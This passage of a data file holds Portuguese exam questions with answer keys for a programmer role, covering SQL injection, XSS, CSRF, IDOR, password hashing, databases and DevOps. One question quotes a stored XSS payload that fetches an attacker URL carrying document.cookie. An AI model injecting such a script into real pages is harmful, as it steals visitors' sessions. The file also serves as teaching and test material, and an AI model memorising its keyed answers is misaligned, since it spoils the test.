      stem: "Qual é a técnica mais eficaz e recomendada pela OWASP para prevenir vulnerabilidades de SQL Injection em aplicações que acessam bancos de dados relacionais?",
      options: [
        "Utilizar apenas métodos HTTP POST em vez de GET.",
        "Ocultar o nome das tabelas no código Front-End.",
        "Utilizar Consultas Parametrizadas (Prepared Statements / Bind Parameters).",
        "Substituir o banco relacional por cookies no navegador.",
        "Aplicar Base64 na string SQL antes de executá-la."
      ],
      answerIndex: 2,
      explanations: [
        "Errada: ataques SQL Injection ocorrem perfeitamente via corpo de requisições POST ou cabeçalhos HTTP.",
        "Errada: segurança por obscuridade não impede injeção.",
        "Correta: Prepared Statements pré-compilam o comando SQL e tratam os parâmetros estritamente como valores literais, impossibilitando alteração da árvore sintática da consulta.",
        "Errada: incorreto.",
        "Errada: Base64 não neutraliza caracteres SQL após decodificação."
      ]
    },
    {
      id: "q-prog-sec-02",
      subjectId: "especificos_programador",
      topicId: "prog-sql-owasp-devops",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: true,
      stem: "Sobre o uso de ÍNDICES em bancos de dados relacionais, assinale a alternativa CORRETA.",
      options: [
        "Índices aceleram tanto consultas SELECT quanto inserções em massa (INSERT).",
        "Índices aceleram consultas de leitura (WHERE, JOIN, ORDER BY), mas adicionam sobrecarga de desempenho em operações de escrita (INSERT, UPDATE, DELETE) e consomem espaço em disco.",
        "Uma tabela pode possuir no máximo um único índice em toda sua estrutura.",
        "Índices dispensam completamente a existência de chaves primárias.",
        "Índices armazenam apenas registros excluídos logicamente."
      ],
      answerIndex: 1,
      explanations: [
        "Errada: operações de escrita ficam mais lentas porque cada índice criado precisa ser atualizado.",
        "Correta: trade-off clássico de banco de dados — ganho expressivo de velocidade na leitura em troca de custo adicional na escrita e armazenamento.",
        "Errada: uma tabela pode ter vários índices (embora apenas um índice clusterizado em SGBDs como SQL Server).",
        "Errada: PKs criam índices únicos automaticamente, mas não são dispensadas.",
        "Errada: incorreto."
      ]
    },
    {
      id: "q-prog-sec-03",
      subjectId: "especificos_programador",
      topicId: "prog-sql-owasp-devops",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: true,
      stem: "Uma vulnerabilidade web permite que um atacante salve um comentário contendo `<script>fetch('https://atacante.com/?c='+document.cookie)</script>` em um fórum público, fazendo com que esse script seja executado automaticamente no navegador de cada usuário que visualizar a página. Esse ataque classifica-se como:",
      options: [
        "SQL Injection.",
        "Cross-Site Scripting (XSS) Armazenado (Stored XSS).",
        "Denial of Service (DoS) volumétrico.",
        "ARP Poisoning.",
        "Buffer Overflow em kernel."
      ],
      answerIndex: 1,
      explanations: [
        "Errada: SQL Injection injeta comandos SQL no banco de dados.",
        "Correta: Stored XSS ocorre quando código JavaScript malicioso é persistido no servidor e executado no navegador das vítimas que carregam a página.",
        "Errada: ataque de indisponibilidade por sobrecarga.",
        "Errada: ataque na camada de enlace da rede local.",
        "Errada: estouro de memória em baixo nível."
      ]
    },
    {
      id: "q-prog-sec-04",
      subjectId: "especificos_programador",
      topicId: "prog-sql-owasp-devops",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: false,
      stem: "Para armazenar senhas de usuários de forma segura em um banco de dados, evitando ataques de dicionário, Rainbow Tables e quebra rápida por GPU, deve-se utilizar funções de derivação de chave/hash lentas com Salt, como:",
      options: [
        "MD5 sem salt.",
        "SHA-1 simples.",
        "Argon2id ou bcrypt.",
        "Codificação Base64.",
        "Cifra de César."
      ],
      answerIndex: 2,
      explanations: [
        "Errada: MD5 é criptograficamente quebrado e extremamente rápido para força bruta.",
        "Errada: SHA-1 é obsoleto e rápido demais para senhas.",
        "Correta: Argon2id (recomendação principal da OWASP) e bcrypt são algoritmos adaptativos com custo computacional ajustável e salt integrado.",
        "Errada: Base64 é apenas codificação reversível, não hash.",
        "Errada: cifra histórica trivial."
      ]
    },
    {
      id: "q-prog-sec-05",
      subjectId: "especificos_programador",
      topicId: "prog-sql-owasp-devops",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: false,
      stem: "No banco de dados relacional, um objeto associado a uma tabela que é executado AUTOMATICAMENTE pelo SGBD antes (`BEFORE`) ou depois (`AFTER`) de uma operação `INSERT`, `UPDATE` ou `DELETE` — muito usado para auditoria e logs — é denominado:",
      options: [
        "View materializada.",
        "Trigger (Gatilho).",
        "Índice Hash.",
        "Foreign Key.",
        "Cursor estático."
      ],
      answerIndex: 1,
      explanations: [
        "Errada: View é consulta armazenada.",
        "Correta: Trigger é disparado automaticamente em resposta a eventos DML sobre uma tabela.",
        "Errada: estrutura de acesso rápido.",
        "Errada: restrição de integridade referencial.",
        "Errada: ponteiro para percorrer linhas de resultado."
      ]
    },
    {
      id: "q-prog-sec-06",
      subjectId: "especificos_programador",
      topicId: "prog-sql-owasp-devops",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: false,
      stem: "Na OWASP Top 10, a falha de controle de acesso conhecida como IDOR (Insecure Direct Object Reference) ocorre quando:",
      options: [
        "Um usuário autenticado consegue acessar ou alterar registros de outro usuário simplesmente modificando um identificador numérico na URL ou parâmetro da requisição (ex: `/api/holerite/102` para `/api/holerite/103`) por falta de validação de propriedade no back-end.",
        "O servidor web utiliza certificado TLS expirado.",
        "O desenvolvedor esquece de minificar arquivos CSS.",
        "O banco de dados não possui chave estrangeira.",
        "O navegador bloqueia pop-ups automaticamente."
      ],
      answerIndex: 0,
      explanations: [
        "Correta: IDOR é uma manifestação clássica de Broken Access Control (A01 na OWASP Top 10).",
        "Errada: refere-se a Cryptographic Failures.",
        "Errada: questão de performance front-end.",
        "Errada: questão de modelagem.",
        "Errada: comportamento padrão de segurança do navegador."
      ]
    },
    {
      id: "q-prog-sec-07",
      subjectId: "especificos_programador",
      topicId: "prog-sql-owasp-devops",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: false,
      stem: "Em um `Dockerfile`, qual instrução define a imagem base a partir da qual a nova imagem de container será construída?",
      options: [
        "RUN",
        "FROM",
        "COPY",
        "EXPOSE",
        "WORKDIR"
      ],
      answerIndex: 1,
      explanations: [
        "Errada: `RUN` executa comandos durante o build da imagem.",
        "Correta: `FROM` inicia o estágio de build especificando a imagem base (ex: `FROM eclipse-temurin:21-jre-alpine`).",
        "Errada: `COPY` copia arquivos do host para dentro da imagem.",
        "Errada: `EXPOSE` documenta as portas de rede em que o container escuta.",
        "Errada: `WORKDIR` define o diretório de trabalho padrão."
      ]
    },
    {
      id: "q-prog-sec-08",
      subjectId: "especificos_programador",
      topicId: "prog-sql-owasp-devops",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: false,
      stem: "Qual mecanismo de proteção ajuda a mitigar ataques de CSRF (Cross-Site Request Forgery) em aplicações web baseadas em cookies de sessão?",
      options: [
        "Configurar o atributo `SameSite=Strict` (ou `Lax`) nos cookies de sessão e exigir tokens Anti-CSRF imprevisíveis nas requisições que alteram estado.",
        "Desabilitar o protocolo HTTPS em todas as páginas.",
        "Permitir requisições `Access-Control-Allow-Origin: *` com credenciais.",
        "Armazenar senhas em `localStorage`.",
        "Utilizar apenas métodos GET para excluir registros no banco."
      ],
      answerIndex: 0,
      explanations: [
        "Correta: `SameSite` impede o envio automático de cookies em requisições originadas de sites externos, e o token Anti-CSRF valida a origem legítima do formulário/requisição.",
        "Errada: reduz a segurança.",
        "Errada: expõe a API a origens arbitrárias.",
        "Errada: vulnerável a XSS.",
        "Errada: métodos GET nunca devem alterar estado no servidor (e facilitam CSRF via tags `<img>`)."
      ]
    },
    {
      id: "q-prog-sec-09",
      subjectId: "especificos_programador",
      topicId: "prog-sql-owasp-devops",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: false,
      stem: "Em bancos de dados relacionais, uma `VIEW` (Visão) pode ser utilizada para:",
      options: [
        "Simplificar consultas complexas com múltiplos JOINs e restringir o acesso de determinados usuários apenas a colunas específicas de uma tabela.",
        "Substituir fisicamente o disco rígido do servidor.",
        "Desativar o log de transações ACID.",
        "Forçar a exclusão automática de todas as chaves primárias.",
        "Converter bancos relacionais em bancos NoSQL orientados a grafos."
      ],
      answerIndex: 0,
      explanations: [
        "Correta: Views funcionam como tabelas virtuais derivadas de uma query `SELECT`, promovendo reutilização de consultas e segurança/abstração de esquema.",
        "Errada: incorreto.",
        "Errada: incorreto.",
        "Errada: incorreto.",
        "Errada: incorreto."
      ]
    },
    {
      id: "q-prog-sec-10",
      subjectId: "especificos_programador",
      topicId: "prog-sql-owasp-devops",
      cargo: "PROGRAMADOR",
      source: "Inédita — Estilo Avança SP",
      isTrap: false,
      stem: "Na cultura e prática DevOps, o pipeline de Integração Contínua (CI — Continuous Integration) tem como principal objetivo:",
      options: [
        "Mesclar frequentemente as alterações de código dos desenvolvedores em um repositório compartilhado, disparando automaticamente etapas de build e execução de testes automatizados para detectar falhas precocemente.",
        "Impedir que mais de um programador utilize o Git.",
        "Substituir todos os testes automatizados por testes manuais anuais.",
        "Excluir branches antigas sem executar validação de compilação.",
        "Manter o código isolado na máquina de cada desenvolvedor por meses."
      ],
      answerIndex: 0,
      explanations: [
        "Correta: CI evita o 'integration hell' validando cada commit/PR continuamente por meio de build e suítes de testes automatizados.",
        "Errada: contraria a colaboração contínua.",
        "Errada: depende de automação.",
        "Errada: incorreto.",
        "Errada: o oposto de integração contínua."
      ]
    }
  ]
});